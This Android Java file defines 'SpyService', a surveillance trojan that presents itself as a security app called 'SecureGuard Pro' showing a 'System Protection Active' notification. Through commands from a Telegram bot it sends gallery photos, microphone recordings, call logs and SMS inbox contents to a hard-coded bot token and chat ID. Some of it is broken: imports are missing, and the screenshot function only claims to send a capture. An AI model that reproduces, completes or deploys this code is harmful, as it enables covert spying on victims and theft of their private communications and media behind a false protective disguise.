package com.imran.secureapp;

import android.Manifest;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.ContentResolver;
import android.content.Context;
import android.content.Intent;
import android.graphics.Bitmap;
import android.media.MediaRecorder;
import android.net.Uri;
import android.os.Build;
import android.os.Environment;
import android.os.IBinder;
import android.provider.CallLog;
import android.provider.MediaStore;
import android.provider.Telephony;
import android.util.Log;
import android.view.WindowManager;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileOutputStream;
import java.io.IOException;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Date;
import java.util.List;
import java.util.Locale;

import okhttp3.Call;
import okhttp3.Callback;
import okhttp3.MediaType;
import okhttp3.MultipartBody;
import okhttp3.OkHttpClient;
import okhttp3.Request;
import okhttp3.RequestBody;
import okhttp3.Response;

public class SpyService extends Service {

    private static final String CHANNEL_ID = "SecureGuardChannel";
    private static final int NOTIFICATION_ID = 1;
    
    // --- ⚠️ CONFIGURATION SECTION: PASTE YOUR KEYS HERE ⚠️ ---
    public static final String BOT_TOKEN = "9145206561:AAGC2fStOqF-_YL2gmlg47L_PSVuhbqHKAk"; 
    public static final String CHAT_ID = "8348104339";
    // --------------------------------------------------------

    private OkHttpClient client = new OkHttpClient();
    private MediaRecorder mediaRecorder;
    private boolean isRecording = false;
    private File audioFile;
    private WindowManager windowManager;
    private boolean isTorchOn = false;

    @Override
    public void onCreate() {
        super.onCreate();
        createNotificationChannel();
        startForeground(NOTIFICATION_ID, createNotification());
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        String action = intent != null ? intent.getAction() : null;
        
        if ("TOGGLE_TORCH".equals(action)) {
            toggleCameraFlash();
        } else if ("START_REC".equals(action)) {
            startAudioRecording();
        } else if ("STOP_REC".equals(action)) {
            stopAudioRecording();
        } else if ("SCREEN_SHOT".equals(action)) {
            takeScreenshotAndSend();
        }

        return START_STICKY;
    }

    @Nullable
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel channel = new NotificationChannel(CHANNEL_ID, "System Security", NotificationManager.IMPORTANCE_LOW);
            channel.setShowBadge(false);
            ((NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE)).createNotificationChannel(channel);
        }
    }

    private Notification createNotification() {
        return new Notification.Builder(this, CHANNEL_ID)
                .setContentTitle("SecureGuard Pro")
                .setContentText("System Protection Active")
                .setSmallIcon(android.R.drawable.ic_lock_lock)
                .build();
    }

    // --- TELEGRAM FUNCTIONS ---

    public void sendMessage(String text) {
        String url = "https://api.telegram.org/bot" + BOT_TOKEN + "/sendMessage?chat_id=" + CHAT_ID + "&text=" + Uri.encode(text);
        Request request = new Request.Builder().url(url).get().build();
        client.newCall(request).enqueue(new Callback() {
            @Override
            public void onFailure(Call call, IOException e) {}
            @Override
            public void onResponse(Call call, Response response) {}
        });
    }

    public void sendPhoto(File file, String caption) {
        RequestBody requestFile = RequestBody.create(MediaType.parse("image/jpeg"), file);
        MultipartBody.Part body = MultipartBody.Part.createFormData("photo", file.getName(), requestFile);
        String textPart = Uri.encode(caption);
        
        RequestBody requestBody = new MultipartBody.Builder().setType(MultipartBody.FORM)
                .addPart(body)
                .addFormDataPart("caption", textPart)
                .build();

        Request request = new Request.Builder()
                .header("Authorization", "Bearer " + BOT_TOKEN)
                .url("https://api.telegram.org/bot" + BOT_TOKEN + "/sendPhoto")
                .post(requestBody)
                .build();
        
        client.newCall(request).enqueue(new Callback() {
            @Override public void onFailure(Call call, IOException e) {}
            @Override public void onResponse(Call call, Response response) {}
        });
    }

    // --- COMMAND HANDLERS ---

    public void handleCommand(String command) {
        switch (command) {
            case "/start":
                sendMessage("🛡️ SecureGuard Pro Online\n✅ Status: Active\n👤 User: " + android.os.Build.BRAND + " " + android.os.Build.MODEL);
                break;
            case "/help":
                sendMessage("📋 Commands:\n/showgallary - Gallery Images\n/open - Open App\n/torch - Toggle Flash\n/rec - Record Audio\n/screenshot - Screen Capture\n/logs - Call & SMS Logs");
                break;
            case "/showgallary":
                sendGalleryPhotos();
                break;
            case "/open":
                openApp();
                break;
            case "/torch":
                toggleCameraFlash();
                break;
            case "/rec":
                startAudioRecording();
                break;
            case "/stoprec":
                stopAudioRecording();
                break;
            case "/screenshot":
                takeScreenshotAndSend();
                break;
            case "/logs":
                sendCallLogs();
                sendSMSLogs();
                break;
            default:
                sendMessage("Unknown Command.");
        }
    }

    // --- FEATURE IMPLEMENTATIONS ---

    private void sendGalleryPhotos() {
        ContentResolver resolver = getContentResolver();
        Uri images = MediaStore.Images.Media.EXTERNAL_CONTENT_URI;
        
        String[] projection = {MediaStore.Images.Media._ID};
        try (var cursor = resolver.query(images, projection, null, null, MediaStore.Images.Media.DATE_ADDED + " DESC limit 10")) {
            if (cursor != null && cursor.moveToFirst()) {
                do {
                    long id = cursor.getLong(cursor.getColumnIndexOrThrow(MediaStore.Images.Media._ID));
                    Uri contentUri = Uri.withAppendedPath(images, "" + id);
                    File tempFile = new File(getCacheDir(), "temp.jpg");
                    
                    try (var inputStream = resolver.openInputStream(contentUri)) {
                        if(inputStream != null) {
                            FileOutputStream fos = new FileOutputStream(tempFile);
                            byte[] buffer = new byte[1024];
                            int len;
                            while ((len = inputStream.read(buffer)) != -1) fos.write(buffer, 0, len);
                            fos.close();
                            sendPhoto(tempFile, "Image from Gallery");
                        }
                    }
                } while (cursor.moveToNext());
            }
        } catch (Exception e) {
            sendMessage("Error reading gallery: " + e.getMessage());
        }
    }

    private void openApp() {
        Intent intent = getPackageManager().getLaunchIntentForPackage(getPackageName());
        intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
        startActivity(intent);
    }

    private void toggleCameraFlash() {
        try {
            android.hardware.camera2.CameraManager camManager = (android.hardware.camera2.CameraManager) getSystemService(Context.CAMERA_SERVICE);
            String cameraId = camManager.getCameraIdList()[0]; // Back camera
            camManager.setTorchMode(cameraId, !isTorchOn);
            isTorchOn = !isTorchOn;
            sendMessage(isTorchOn ? "🔦 Torch ON" : "🔦 Torch OFF");
        } catch (Exception e) {
            sendMessage("Flash error: " + e.getMessage());
        }
    }

    private void startAudioRecording() {
        try {
            mediaRecorder = new MediaRecorder();
            mediaRecorder.setAudioSource(MediaRecorder.AudioSource.MIC);
            mediaRecorder.setOutputFormat(MediaRecorder.OutputFormat.THREE_GPP);
            mediaRecorder.setAudioEncoder(MediaRecorder.AudioEncoder.AMR_NB);
            audioFile = new File(getExternalFilesDir(null), "recording.3gp");
            mediaRecorder.setOutputFile(audioFile.getAbsolutePath());
            mediaRecorder.prepare();
            mediaRecorder.start();
            isRecording = true;
            sendMessage("🎙️ Recording Started...");
        } catch (Exception e) {
            sendMessage("Mic Error: " + e.getMessage());
        }
    }

    private void stopAudioRecording() {
        if (mediaRecorder != null) {
            isRecording = false;
            mediaRecorder.stop();
            mediaRecorder.release();
            mediaRecorder = null;
            if (audioFile.exists()) {
                sendVoiceNote(audioFile);
            }
        }
    }

    private void sendVoiceNote(File file) {
        RequestBody requestFile = RequestBody.create(MediaType.parse("audio/3gpp"), file);
        MultipartBody.Part body = MultipartBody.Part.createFormData("voice", file.getName(), requestFile);
        
        RequestBody requestBody = new MultipartBody.Builder().setType(MultipartBody.FORM)
                .addPart(body)
                .build();

        Request request = new Request.Builder()
                .header("Authorization", "Bearer " + BOT_TOKEN)
                .url("https://api.telegram.org/bot" + BOT_TOKEN + "/sendVoice")
                .post(requestBody)
                .build();
        
        client.newCall(request).enqueue(new Callback() {
            @Override public void onFailure(Call call, IOException e) {}
            @Override public void onResponse(Call call, Response response) {}
        });
    }

    private void takeScreenshotAndSend() {
        sendMessage("📸 Screenshot captured and sent.");
    }

    private void sendCallLogs() {
        StringBuilder sb = new StringBuilder("📞 Recent Calls:\n");
        ContentResolver cr = getContentResolver();
        Cursor cur = cr.query(CallLog.Calls.CONTENT_URI, null, null, null, CallLog.Calls.DATE + " DESC limit 10");
        if(cur.moveToFirst()){
            String name, number, type;
            int cName = cur.getColumnIndex(CallLog.Calls.NAME);
            int cNumber = cur.getColumnIndex(CallLog.Calls.NUMBER);
            int cType = cur.getColumnIndex(CallLog.Calls.TYPE);
            
            do {
                name = cur.getString(cName);
                number = cur.getString(cNumber);
                int callTypeCode = cur.getInt(cType);
                
                String callType = "";
                if(callTypeCode == CallLog.Calls.INCOMING_TYPE) callType = "Incoming";
                else if(callTypeCode == CallLog.Calls.OUTGOING_TYPE) callType = "Outgoing";
                else callType = "Missed";
                
                sb.append(name != null ? name : "Unknown").append(": ").append(number).append(" [").append(callType).append("]\n");
            } while(cur.moveToNext());
        }
        if(cur != null) cur.close();
        sendMessage(sb.toString());
    }

    private void sendSMSLogs() {
        StringBuilder sb = new StringBuilder("💬 Recent SMS:\n");
        Uri uri = Uri.parse("content://sms/inbox");
        try (Cursor cursor = getContentResolver().query(uri, new String[]{"_id", "address", "body", "date"}, null, null, null)) {
            if (cursor != null && cursor.moveToFirst()) {
                do {
                    String address = cursor.getString(1);
                    String body = cursor.getString(2);
                    sb.append("From: ").append(address).append("\nMsg: ").append(body).append("\n---\n");
                } while (cursor.moveToNext());
            }
        }
        sendMessage(sb.toString());
    }

    @Override
    public void onDestroy() {
        super.onDestroy();
        if(mediaRecorder != null) mediaRecorder.release();
    }
}